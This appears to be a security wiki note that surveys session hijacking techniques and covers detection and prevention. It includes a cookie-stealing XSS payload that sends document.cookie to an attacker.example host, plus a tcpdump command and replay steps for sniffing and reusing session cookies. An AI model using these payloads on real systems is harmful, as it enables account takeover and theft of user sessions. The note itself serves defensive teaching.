# Types of Session Hijacking

Session hijacking is an attack where an attacker takes control of a valid user session by stealing, predicting, or otherwise obtaining a session identifier without going through authentication themselves. The identifier is the target — once an attacker holds it, the server has no way to distinguish the attacker's requests from the legitimate user's, because that is exactly what a session identifier is designed to do. The techniques below are grouped by how the identifier is obtained.

## 1. Network-Based Session Hijacking

### Packet Sniffing

- The attacker captures network traffic to read session identifiers off the wire.
- Practical whenever the application does not enforce HTTPS end-to-end, or the attacker sits on the same unsecured network (open Wi-Fi, a compromised switch).

```bash
# On the same network segment, capture and filter for Cookie headers in cleartext HTTP
sudo tcpdump -A -i wlan0 'tcp port 80' | grep -i 'Cookie:'
```

If the capture shows a `Cookie: session=...` header on an HTTP (not HTTPS) request, replaying that exact header value in a request to the target from the attacker's own browser (via DevTools or `curl -H`) hijacks the session — no credentials needed.

## 2. Client-Side Session Hijacking

### Cross-Site Scripting (XSS)

- An attacker injects JavaScript into a vulnerable page; the script reads `document.cookie` and exfiltrates it to an attacker-controlled endpoint.
- Effective only when the session cookie is **not** marked `HttpOnly` — see [[Cookie-Attributes]] for the attribute that blocks this specific vector.

```html
<script>fetch('https://attacker.example/c?'+document.cookie)</script>
```

### Malicious Browser Extensions

- A rogue or compromised extension holds broad permissions to read cookies and `localStorage`/`sessionStorage` across every site the victim visits, and can exfiltrate session identifiers without any application-level vulnerability at all.

## 3. Session Fixation

- The attacker sets or predicts a session identifier and gets the victim to authenticate while using it (e.g., a link containing `?PHPSESSID=attacker-chosen-value`).
- The victim logs in; if the application does not regenerate the identifier on authentication, the attacker's pre-chosen value is now a valid, authenticated session they already know.
- See [[Session-Fixation]] for the full three-request test and why disabling identifier reuse ("strict mode") alone does not fix it.

## 4. Man-in-the-Middle (MITM) Attacks

- The attacker sits between client and server (rogue AP, ARP spoofing, a malicious proxy) and intercepts or modifies session tokens in transit.
- Distinct from passive packet sniffing in that the attacker can actively rewrite requests/responses, not just read them; occurs when HTTPS is absent or its certificate is not properly validated by the client (e.g., a thick client that ignores TLS errors).

## 5. Cross-Site Request Forgery (CSRF) with Session Abuse

- The attacker does not steal the session identifier at all — they get the victim's browser to submit a state-changing request using the session it already holds, relying on the browser's automatic cookie attachment.
- This is session *abuse*, not session *theft*; it is defeated by anti-CSRF tokens and `SameSite`, not by protecting the identifier's confidentiality. See [[Cookie-Attributes]]'s `SameSite` section for the browser-side control and its `Lax`-mode limitation.

## 6. Session ID Prediction / Brute Force

- If session identifiers are generated with insufficient entropy (sequential, timestamp-derived, or a short/predictable keyspace) an attacker can guess or brute-force a valid one directly, with no interaction with the victim required.
- See [[Session-Token-Entropy-Testing]] for how to measure whether a given identifier scheme is actually resistant to this.

## 7. Session Sidejacking

- A narrower case of packet sniffing: the login request is protected by HTTPS but subsequent page requests fall back to HTTP, so the session cookie is captured in cleartext *after* authentication even though credentials never were.

## 8. Browser History, Logs, and Referer Leakage

- Applications that put the session identifier in the URL (rather than a cookie) leak it wherever URLs get logged or forwarded: browser history, server/proxy access logs, and the `Referer` header sent to any third-party resource loaded from the page.

## 9. Physical Access Hijacking

- An attacker with access to an unlocked or shared device simply uses the existing authenticated session — no network or application vulnerability involved.

## Detection

- **Anomalous session reuse**: the same session identifier used from two IP addresses or user-agents in a short window, or from a new geolocation with no intervening login, is the strongest signal of hijacking-in-progress.
- **Session ID in server/proxy logs**: grep access logs for the session cookie's name appearing as a URL parameter rather than only in headers — a sign the application (or a bookmarked/shared link) is leaking it via the URL.
- **Cleartext session traffic**: passive network monitoring or a proxy history review (Burp Suite) showing the session cookie sent over plain HTTP at any point in the flow, including on non-login pages.
- **Missing `Set-Cookie` regeneration**: capture the pre-auth and post-auth cookie jars and diff them — no new `Set-Cookie` after a successful login is the signature of exploitable session fixation.

## Prevention Techniques

- Enforce HTTPS across the entire application, not just the login page (defeats sniffing, sidejacking, and MITM).
- Use `Secure`, `HttpOnly`, and `SameSite` cookie attributes — see [[Cookie-Attributes]] for each.
- Regenerate session identifiers after login and any privilege change (defeats fixation).
- Implement session expiration and inactivity timeouts, and give users a visible "log out of all sessions" control.
- Protect against XSS (output encoding, CSP) and CSRF (tokens, `SameSite`) as the two application-layer paths to hijacking.
- Never place session identifiers in URLs; use cookies exclusively for session state.

## References

- [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [OWASP Web Security Testing Guide — Session Management Testing](https://owasp.org/www-project-web-security-testing-guide/)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)

## Related
- [[Session-Management-Vulnerabilities]] — underlying weaknesses that enable hijacking
- [[Session-Management/Session-Management|Session Management]] — session-handling fundamentals
- [[Cookies]] — session cookies as the hijacking target
- [[Cookie-Attributes]] — flags that reduce hijacking risk
- [[Session-Fixation]] — technique 3 in depth, including why strict mode is not the fix
- [[Session-Donation]] — the inverse attack, where the attacker gives the victim a session
- [[Session-Token-Entropy-Testing]] — measuring the randomness that technique 6 attacks
